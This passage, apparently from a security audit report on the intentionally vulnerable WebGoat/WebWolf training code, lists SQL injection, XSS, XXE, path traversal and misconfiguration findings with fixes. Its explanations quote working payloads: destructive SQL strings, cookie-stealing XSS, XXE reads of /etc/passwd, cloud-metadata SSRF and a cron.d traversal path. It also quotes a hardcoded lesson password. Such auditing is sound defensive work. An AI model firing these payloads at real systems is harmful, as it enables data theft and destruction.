- **Explanation**: `RandomStringUtils.randomAlphabetic` from commons-lang uses `java.util.Random` (or a ThreadLocalRandom-backed source), which is not cryptographically secure and is seeded from predictable sources. A 10-character alphabetic salt derived from a weak PRNG is guessable, and it is also regenerated only once per JVM start and shared by all requests, so it is not per-user or per-session. The salt therefore provides no meaningful protection as a secret; use `SecureRandom` and, more importantly, replace the scheme with a keyed MAC/HMAC as noted above.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into the SQL query and executed with `Statement.executeQuery()`. An attacker can inject arbitrary SQL, e.g. `Smith' UNION SELECT ... --` or `' OR '1'='1`, to read data from other tables (the code itself concatenates and echoes the attacker's query, confirming it is fully attacker-controlled). Impact: full read access to the database tables reachable by the application user, and depending on the DB/driver, stacked-query or time-based attacks. The `unionQueryChecker` regex only detects the string "UNION" for lesson-grading purposes; it does not sanitize or block anything. The correct fix is a parameterized `PreparedStatement` with `?` placeholders.

### [MEDIUM] Verbose error messages reflect SQL exceptions and executed query to the user
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:58-60`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    return failed(this)
        .output(this.getClass().getName() + " : " + e.getMessage() + YOUR_QUERY_WAS + query)
        .build();
}
```
- **Explanation**: Raw exception messages (including driver/DB error details and the fully reconstructed SQL statement) are returned verbatim in the HTTP response. This information disclosure helps an attacker fingerprint the database type, schema, and query structure to refine injection payloads, and it also echoes back unvalidated user input, which can facilitate reflected cross-site scripting if the response body is rendered without encoding on the client side.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string concatenation in `access_log` query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The user-controlled request parameter `action_string` (bound at line 43 to `POST /SqlInjection/attack10`) is concatenated directly into the SQL statement and executed with a plain `java.sql.Statement` instead of a `PreparedStatement` with parameter binding. An attacker can inject arbitrary SQL, e.g. `action_string = x'; DROP TABLE access_log; --` (which the lesson logic itself anticipates, since it treats a missing table as "success"), or use `UNION SELECT` / blind boolean payloads to read arbitrary tables accessible to the application's database user. Impact: full read access to (and destruction of) data in the backend HSQLDB, and in `executeQuery` context stacked queries are also attempted since the driver may allow multiple statements. The fix is to use a parameterized query (`WHERE action LIKE ?` with `%" + ... ` binding `"%"+action+"%"` via `PreparedStatement`).

### [LOW] Reflection of raw exception message into response output (potential XSS / info leak)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79-82` (also lines 90-92)
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
- **Explanation**: Exception messages (SQL errors at line 80, generic exceptions at line 91) are concatenated into the response `output` without HTML encoding. Database error messages frequently echo back portions of the attacker-supplied SQL/input (e.g. the malformed token near the injected string). If the client renders the `output` field as HTML, an attacker can craft input whose echoed exception text contains markup such as `<img src=x onerror=...>`, resulting in reflected XSS in the victim's browser session, and the raw DB error text also leaks internal schema details. The message should be HTML-escaped before inclusion in the output.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection in userid parameter despite PreparedStatement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: Although a `PreparedStatement` is used, only `login_count` is bound as a parameter (line 65). The `accountName` (the `userid` request parameter) is directly concatenated into the query string before the statement is prepared, so any attacker-supplied SQL is executed. A request such as `userid=1 OR 1=1&login_count=1` bypasses the parameterization and returns all rows (which is exactly what the >=6 rows check at line 79 rewards), but more impactful payloads such as `userid=1;DROP TABLE user_data--` (depending on driver batch support) or `userid=' UNION SELECT ...` allow full arbitrary reads/writes against the database with the application's connection credentials. Impact: complete compromise of the lesson database (data exfiltration, modification, destruction).

### [MEDIUM] Reflected XSS via unescaped user input in error/success output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:61`
- **CWE**: CWE-79
- **Evidence**:
```java
"Could not parse: "
    + login_count
    + " to a number"
    + "<br> Your query was: "
    + queryString.replace("?", login_count))
```
(also lines 82, 90, 97, 104, 114)
- **Explanation**: The raw, attacker-controlled `login_count` and `userid` values are echoed back into the response as HTML (`<br>` tags confirm the output is rendered as HTML by the client) without any output encoding. A request with `login_count=<img src=x onerror=alert(document.cookie)>` (or any script payload) causes the payload to be reflected into the victim's browser, executing attacker JavaScript in the context of the WebGoat session (session hijacking, credential theft, CSRF against the authenticated user). The same reflection occurs on every failed/success path, including via `sqle.getMessage()` at line 104, making it trivially reachable.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL Injection in employee lookup query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL statement and executed via `Statement.executeQuery()`. An attacker can submit e.g. `name = ' OR '1'='1` (or `name = ' OR 1=1 --`) to bypass the `auth_tan` check and dump the entire `employees` table (including salaries/TANs), or use `UNION SELECT` to extract data from arbitrary tables. The returned rows are rendered back in an HTML table, giving direct feedback for data exfiltration. Parameterized queries (`PreparedStatement`) must be used instead.

### [HIGH] Second-order SQL Injection via access log writer
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137-142`
- **CWE**: CWE-89
- **Evidence**:
```java
String logQuery =
    "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";

try {
  Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
  statement.executeUpdate(logQuery);
```
- **Explanation**: The `log()` helper builds the `INSERT` by string concatenation. Although single quotes are replaced with double quotes at line 132, this sanitization is incomplete: an attacker can inject a double quote followed by a single quote (e.g. `name = ' OR 1=1; -- "` producing `action` ending in `" OR 1=1; -- "`), or simply supply double quotes in the payload which terminate/reshape the log string literal and re-introduce a quote into the SQL context. This allows injection into the `INSERT` (e.g., stacked statements appending/ modifying log rows or, depending on the DB, executing additional statements). The log query must be built with a `PreparedStatement`.

### [MEDIUM] Reflected XSS via unescaped query results and exception messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118,89,95`
- **CWE**: CWE-79
- **Evidence**:
```java
table.append("<td>" + results.getString(i) + "</td>");
...
.output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
```
- **Explanation**: Database values are concatenated into an HTML table without HTML encoding, and raw `SQLException.getMessage()` strings (which can contain attacker-controlled SQL fragments) are echoed into the response. An attacker who can inject values into the queried table (or craft an injection causing an error message containing HTML/JavaScript) gets script executed in the browser of anyone viewing the lesson output. Use context-aware HTML escaping for all dynamic output.

### [LOW] Verbose database error messages returned to client
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:87-97`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (SQLException e) {
  return failed(this)
      .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
      .build();
```
- **Explanation**: Raw SQL exception messages are returned to the user, disclosing the underlying SQL syntax, table and column names, and database type. This information significantly lowers the barrier for crafting exploitation payloads for the injection flaws above. Return a generic error message and log the details server-side.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55` (used at `:65`)
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL statement executed with `Statement.execute()` on a connection with write capability (`CONCUR_UPDATABLE`, autocommit disabled, and the result of the injected statement is committed via `connection.commit()`). An attacker can break out of the string literal and append arbitrary statements (e.g., `name = ' OR '1'='1' --` or stacked queries such as `'; UPDATE employees SET salary = 999999 WHERE auth_tan = '3SL99A'; --`), reading or modifying arbitrary table data. Note: in WebGoat this endpoint is intentionally vulnerable as a lesson exercise, but as written it is a fully exploitable SQL injection reachable by any authenticated user of the instance via `POST /SqlInjection/attack9`.

### [LOW] Reflected exception message rendered in response without output encoding
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:86-88`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
    .build();
```
- **Explanation**: The raw `SQLException` message is embedded directly into HTML that is rendered in the browser. Database error messages commonly echo back the offending input (e.g., HSQLDB includes the malformed query/parameter in the error text), so a user-supplied value such as `name` containing `<script>...` or `<img src=x onerror=...>` can be reflected into the page through the SQL error path, enabling reflected XSS against other users of the same session/browser context. The message should be HTML-encoded before being placed in output.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [HIGH] Insecure deserialization of untrusted XML input with XStream (CVE-2013-7285 pattern)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
@PostMapping("/VulnerableComponents/attack1")
public @ResponseBody AttackResult completed(@RequestParam String payload) {
  XStream xstream = new XStream();
  xstream.setClassLoader(Contact.class.getClassLoader());
  xstream.alias("contact", ContactImpl.class);
  xstream.ignoreUnknownElements();
  ...
  contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The raw, attacker-controlled `payload` request parameter is passed directly to `xstream.fromXML()` without any security framework configured (`XStream.setupDefaultSecurity`, no allowed-type whitelist, no `allowTypes` restrictions). XStream before version 1.4.18 deserializes arbitrary types from XML, which enables Remote Code Execution via gadget classes available on the classpath (e.g., `ProcessBuilder`, `DynamicProxy`/`EventHandler` based gadget chains as exploited in CVE-2013-7285). The code even acknowledges this by referencing the CVE in the comment on line 50. An attacker can POST a crafted XML document such as a `<dynamic-proxy>` or sorted-set payload invoking arbitrary methods/commands on the server, resulting in full RCE. The input "sanitization" on lines 34–40 only removes whitespace characters and does nothing to restrict deserializable types, so it provides no protection. Any authenticated user able to reach the `/VulnerableComponents/attack1` endpoint can execute arbitrary code on the host.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unencoded `field1` echoed into response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-80 (Improper Neutralization of Script-Related HTML Tags in a Web Page)
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
return success(this)
    .feedback("xss-reflected-5a-success-console")
    .output(cart.toString())
    .build();
...
return failed(this).feedback("xss-reflected-5a-failure").output(cart.toString()).build();
```
- **Explanation**: The attacker-controlled request parameter `field1` is concatenated directly into an HTML string with no output encoding and returned verbatim in the `output` field of the `AttackResult`, which the WebGoat UI renders as HTML. An attacker can craft a URL such as `/CrossSiteScripting/attack5a?QTY1=1&QTY2=1&QTY3=1&QTY4=1&field1=<script>alert(document.cookie)</script>&field2=x` and, when a victim (another user, in a real deployment) follows it, the script executes in the victim's browser session, allowing cookie theft, session hijacking, or DOM manipulation. Note that the unencoded echo occurs in *both* the success branch (line 84) and the failure branch (line 89), so the injection is reflected regardless of whether the value matches `XSS_PATTERN`. The `XSS_PATTERN` regex check is a blacklist-style control that only detects the exact literal pattern `<script>alert(...)</script>` / `<script>console.log(...)</script>` and can be trivially bypassed with event handlers (`<img src=x onerror=alert(1)>`), mixed case/whitespace variants, or `<scr<script>ipt>` splitting — confirming blacklist filtering is not a valid XSS mitigation. The correct fix is contextual output encoding (e.g., OWASP Encoder `forHtml()` on `field1`) before rendering.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection — external entities not disabled when parsing user-supplied XML
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The raw request body (`commentStr`) is fully attacker-controlled and is passed to `comments.parseXml(..., false)`. The boolean flag indicates that external entity resolution is *not* disabled, so the XML parser will process DOCTYPE/ENTITY declarations supplied by the user. An attacker can post a comment containing an external entity referencing a local file (e.g. `file:///.../XXE/<user>/secret.txt`, or any other readable file such as `/etc/passwd`) or an external DTD hosted on a server they control. This lesson is explicitly "blind" — the parsed content is never returned in the response — but the external DTD technique lets the attacker exfiltrate the file contents out-of-band (e.g. parameter entity embedding the file into a URL fetched from the attacker's server). Impact: arbitrary local file read from the WebGoat server, and potential SSRF via `http(s)://` entity URLs, leveraging the application's own privileges. The vulnerable sink should use the secure parsing mode (or disable DTDs entirely), as done elsewhere in the codebase (`parseXml(commentStr, true)`).

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection — external DTD/schema resolution only disabled conditionally
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-82`
- **CWE**: CWE-611
- **Evidence**:
```java
var xif = XMLInputFactory.newInstance();

// TODO fix me disabled for now.
if (securityEnabled) {
  xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
  xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
}

var xsr = xif.createXMLStreamReader(new StringReader(xml));

var unmarshaller = jc.createUnmarshaller();
return (Comment) unmarshaller.unmarshal(xsr);
```
- **Explanation**: `parseXml()` unmarshals attacker-controlled XML (`xml` comes from user-supplied comment input). The hardening properties `ACCESS_EXTERNAL_DTD` and `ACCESS_EXTERNAL_SCHEMA` are only set when the `securityEnabled` flag is `true`; whenever it is `false` (the code comment itself admits this is "disabled for now"), the `XMLInputFactory` is left in its default, unsafe configuration. No DTD disallowance (`SUPPORT_DTD = false`) is applied in either branch, so an attacker can submit a comment containing a DOCTYPE declaration with an external entity, e.g. `<?xml version="1.0"?><!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><author>&xxe;</author>...</comment>`. This allows reading local files, performing SSRF against internal services (`http://169.254.169.254/...`), and, depending on error verbosity, exfiltrating the file contents through the application's error messages or rendered comment list. The fix must not be conditional: set `xif.setProperty(XMLInputFactory.SUPPORT_DTD, false)` and the external-access restrictions unconditionally before `createXMLStreamReader`.

### [LOW] Cross-user state tampering — any user can reset the globally shared comment cache
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:97-101`
- **CWE**: CWE-284
- **Evidence**:
```java
public void reset(WebGoatUser user) {
  comments.clear();
  userComments.remove(user);
  initDefaultComments();
}
```
- **Explanation**: `comments` is a `static` (JVM-wide, singleton-scoped bean) list shared by all users of the application. `reset()` clears this shared list and re-initializes it, without any authorization check tying the operation to the requesting user's own data or an admin role. Any authenticated user who can invoke this method wipes the public comment list for every other user (a denial-of-integrity on shared application state). If the reset is intended only for the lesson administrator, it must be protected by an authorization check; if it is intended to reset only the calling user's data, it must not touch the global `comments` list.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) Injection via Content-Type-controlled XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:58-61`
- **CWE**: CWE-611
- **Evidence**:
```
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
  try {
    Comment comment = comments.parseXml(commentStr, false);
    comments.addComment(comment, user, false);
```
- **Explanation**: The XML body is parsed with external entity processing enabled (`parseXml(commentStr, false)` — the `false` flag disables the secure processing/disallow-DDoL configuration used elsewhere in the lesson code). An attacker can submit a request to `/xxe/content-type` with header `Content-Type: application/xml` and a body containing a malicious DTD, e.g. `<?xml version="1.0"?><!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><text>&xxe;</text></comment>`. The resolved entity content is embedded in the parsed `Comment`, stored in `CommentsCache`, and rendered back in the comments list, enabling arbitrary local file read (and potential SSRF via `http://` entity URLs) on the server. The `checkSolution` check that verifies the comment contains known directory names confirms the parsed file content flows back to the attacker, making this a fully exploitable out-of-band-unnecessary (in-band) XXE file-disclosure vector.

### [LOW] Verbose Exception Stack Trace Returned in HTTP Response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (Exception e) {
  String error = ExceptionUtils.getStackTrace(e);
  attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
}
```
- **Explanation**: The full stack trace of any exception raised while parsing the user-supplied XML is included verbatim in the response output. This leaks internal implementation details (class names, file system paths, library versions) that an attacker can use to fingerprint the deployment and tailor follow-up attacks (e.g., refining XXE payloads or targeting known vulnerable library versions).

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) Injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint takes an unauthenticated-user-controlled raw XML string from `@RequestBody` and parses it with external entity processing enabled (the `false` flag passed to `parseXml` corresponds to disabling external entities/secure processing being off — the lesson's companion `CommentsCache` explicitly enables DTDs/external entities for this path). An attacker can submit a comment containing a DTD with external entities, e.g.:

```xml
<?xml version="1.0"?>
<!DOCTYPE comment [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<comment><text>&xxe;</text></comment>
```

This causes the server to read arbitrary local files (`/etc/passwd`, application configuration, secrets), and via the OOB technique shown in `getSampleDTDFile()` (parameter entity `%file;` embedded into a `send` entity pointing at an external URL) exfiltrate file contents to an attacker-controlled server. Since the parsed comment text is later returned/rendered (`comments.addComment(...)`), in-band disclosure is also possible. Impact: local file disclosure, potential SSRF to internal hosts, and denial of service via entity expansion (billion laughs).

### [MEDIUM] Full Java stack trace returned in the HTTP response on parsing errors
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:59-62`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (Exception e) {
    error = ExceptionUtils.getStackTrace(e);
}
return failed(this).output(error).build();
```
- **Explanation**: Any exception thrown while parsing the attacker-supplied XML (e.g., malformed XML, XML parser errors revealing resolved entity content or file paths) results in the complete internal Java stack trace being embedded in the JSON response returned to the client. This discloses internal class names, library versions, file system paths, and in some XXE failure modes partial contents of the file being referenced (parser error messages often include the offending entity value), aiding further exploitation of the XXE issue and fingerprinting of the deployment.

### [LOW] Host-dependent solution check leaks server OS details
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:65-69`
- **CWE**: CWE-200
- **Evidence**:
```
String[] directoriesToCheck =
    OS.isFamilyMac() || OS.isFamilyUnix()
        ? DEFAULT_LINUX_DIRECTORIES
        : DEFAULT_WINDOWS_DIRECTORIES;
```
- **Explanation**: The success condition reveals which directories exist on the server (`usr`, `etc`, `var` vs. `Windows`, `Program Files`) through the application's success/failure behavior, letting an attacker probe the host operating system by observing which file-read payloads succeed. This is a minor information disclosure that assists exploitation of the XXE file-read vector.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: `multipartFile.getOriginalFilename()` is fully attacker-controlled (a malicious client can set any filename in the multipart request). `Path.resolve()` does not normalize or constrain the result to the base directory, so a filename like `../../../../etc/cron.d/pwn` (or `..\..\..\webapps\app\shell.jsp` on Windows) resolves outside the per-user upload directory (`fileLocation/<username>`). `Files.deleteIfExists()` first deletes any existing file at that arbitrary path (destructive attack), and `Files.copy()` then writes attacker-controlled content to it. An authenticated attacker can overwrite configuration files, cron jobs, or webapp resources, which can escalate to remote code execution. The filename should be sanitized (e.g. `FilenameUtils.getName()` / `Paths.get(filename).getFileName()`) and the resolved path verified to remain within `destinationDir` (e.g. `startsWith()` check) before writing.

### [LOW] Server filesystem path disclosure endpoint
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:63-70`
- **CWE**: CWE-200
- **Evidence**:
```java
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: The unauthenticated-accessible (subject to the app's security config) endpoint returns the raw server-side filesystem location configured via `webwolf.fileserver.location`. This leaks internal directory structure and the absolute path where user uploads are stored, which assists attackers in crafting targeted path-traversal payloads (e.g. determining how many `../` levels are needed to reach writable locations) and in fingerprinting the deployment. If this endpoint is intentionally exposed only for a training lesson, it should still be restricted in production deployments.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Passwords stored and compared in plaintext using NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:84-87`
- **CWE**: CWE-261
- **Evidence**:
```java
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: `NoOpPasswordEncoder` performs a raw string comparison of passwords. Every user password handled by `UserService` is persisted and matched without any hashing. Any read access to the user store (database dump, SQL injection elsewhere, backup leak, log exposure) directly discards all credentials in cleartext. It also means no upgrade path exists if the store is compromised. The Spring Security team explicitly deprecates and documents this encoder as insecure for production use; a `DelegatingPasswordEncoder` with bcrypt/argon2 should be used instead.

### [MEDIUM] Global CSRF protection disabled for all state-changing requests
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```java
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is disabled application-wide, including for the endpoints protected by `anyRequest().authenticated()`. An attacker who lures an authenticated WebWolf user to a malicious page can forge cross-origin POST/PUT/DELETE requests to any authenticated endpoint (e.g., modifying the user's data or triggering state-changing actions) using the victim's ambient session cookie. Combined with the session cookie-based `formLogin` authentication, this makes every authenticated action CSRF-forgeable. CSRF should be enabled, with explicit ignores only where the design requires unauthenticated callbacks.

### [MEDIUM] Unauthenticated POST endpoints allow anonymous abuse of mail/file functionality
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-306
- **Evidence**:
```java
                auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: The `POST /files` and `POST /requests` endpoints accept unauthenticated requests. Anyone with network access to WebWolf can anonymously upload/submit content into other users' mailboxes or file areas (`GET /files/**` and `GET /fileupload/**` are also `permitAll`, so uploaded content is readable by anyone). This enables anonymous storage of arbitrary content on the server (abuse as a free file host / malware staging), targeted phishing: an attacker can plant a file and send the victim a crafted link that lands in the victim's own authenticated session, and resource exhaustion through unauthenticated uploads. If these listeners are intended to receive external mail/HTTP requests, they should at minimum be rate-limited, size-limited, and restricted to expected content types — none of which is enforced here.

### [LOW] Unauthenticated access to password-reset flow pages
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-43`
- **CWE**: CWE-306
- **Evidence**:
```java
                auth.requestMatchers(
                        HttpMethod.GET,
                        "/fileupload/**",
                        "/files/**",
                        "/landing/**",
                        "/PasswordReset/**")
                    .permitAll();
```
- **Explanation**: The wildcard `GET /PasswordReset/**` exposes the entire password-reset flow without authentication. Combined with the plaintext-password storage above, an unauthenticated attacker who can enumerate users and reach reset tokens/links (e.g., tokens delivered via the unauthenticated `/requests` mailbox) may complete account takeover without ever holding an account on the system.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

The code shown delegates user lookup to `UserRepository` and password storage to the caller of `addUser` (password hashing is typically applied by callers, e.g., with a `PasswordEncoder`, before invoking this method — nothing in this snippet confirms plaintext storage, so reporting it would be speculative). Generic `UsernameNotFoundException` messaging is correct practice, and no injection, access-control, or configuration weakness is present in this file.

## src/main/resources/application-webgoat.properties

### [MEDIUM] Spring Boot Actuator `env` and `configprops` endpoints exposed over the web
- **File**: `src/main/resources/application-webgoat.properties:81-82`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` and `configprops` actuator endpoints are web-exposed, and health details are shown to all callers. Unless a separate security configuration locks `/{context-path}/actuator/**` down (not present in this file), any user who can reach the application can enumerate the full environment and configuration, including datasource URLs (`jdbc:hsqldb:file:${user.home}/...`), internal hostnames/ports of WebWolf, the OAuth client setup, and property keys. While Spring Boot's default sanitization masks values matching patterns like `*password*`/`*secret*`, non-sanitized values (paths, URLs, hostnames, keystore location, custom properties) are disclosed verbatim, aiding further attacks. Exposing `env` over the network is a recognized insecure-configuration weakness; only `health` should be exposed, and ideally on a separate management port with authentication.

### [LOW] Stack traces always included in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: With `include-stacktrace=always`, every error response returned to clients contains full Java stack traces, regardless of the client's `Accept` header. An attacker probing the application (e.g., triggering malformed parameters or unhandled exceptions) obtains class names, library versions, internal package structure, file paths, and sometimes query parameters/values embedded in stack frames. This information disclosure significantly eases exploitation of other flaws and fingerprinting of the deployment.

### [LOW] Hardcoded default TLS keystore password committed in configuration
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The TLS keystore password defaults to the well-known string `password`, and the keystore itself is a file shipped with the application (`classpath:goatkeystore.pkcs12`). Anyone with access to the distributed artifact knows the private-key password. If TLS is enabled in a deployment that does not override `WEBGOAT_KEYSTORE_PASSWORD`, an attacker who obtains the application jar (e.g., a public image/artifact) can extract the private key and impersonate the server or decrypt captured TLS traffic for that deployment.

### [LOW] TLS disabled by default — credentials and session tokens sent in cleartext
- **File**: `src/main/resources/application-webgoat.properties:16`
- **CWE**: CWE-319 (Cleartext Transmission of Sensitive Information)
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: HTTPS is only enabled when the operator explicitly sets `WEBGOAT_SSLENABLED`; by default the application serves HTTP on `0.0.0.0` in containerized deployments (per the comments at lines 46–52). Users logging in or holding session cookies transmit those credentials in cleartext, allowing network-level attackers (shared Wi-Fi, container host, intermediate proxies) to capture session tokens and hijack sessions. Secure defaults should enable TLS or, failing that, at minimum mark the session cookie `Secure`/restrict deployments to loopback.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded password embedded in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```js
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password used to authenticate user `Jerry` is hardcoded in JavaScript that is delivered to and visible in the browser. Anyone can open the page source (or DevTools network tab) and read the credential, then replay it directly against `JWT/refresh/login` for arbitrary users, bypassing any intended access control for the JWT refresh flow. Secrets must never ship to the client; authentication should be performed server-side, with credentials supplied by the user at runtime.

### [LOW] Sensitive tokens persisted in `localStorage`
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```js
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
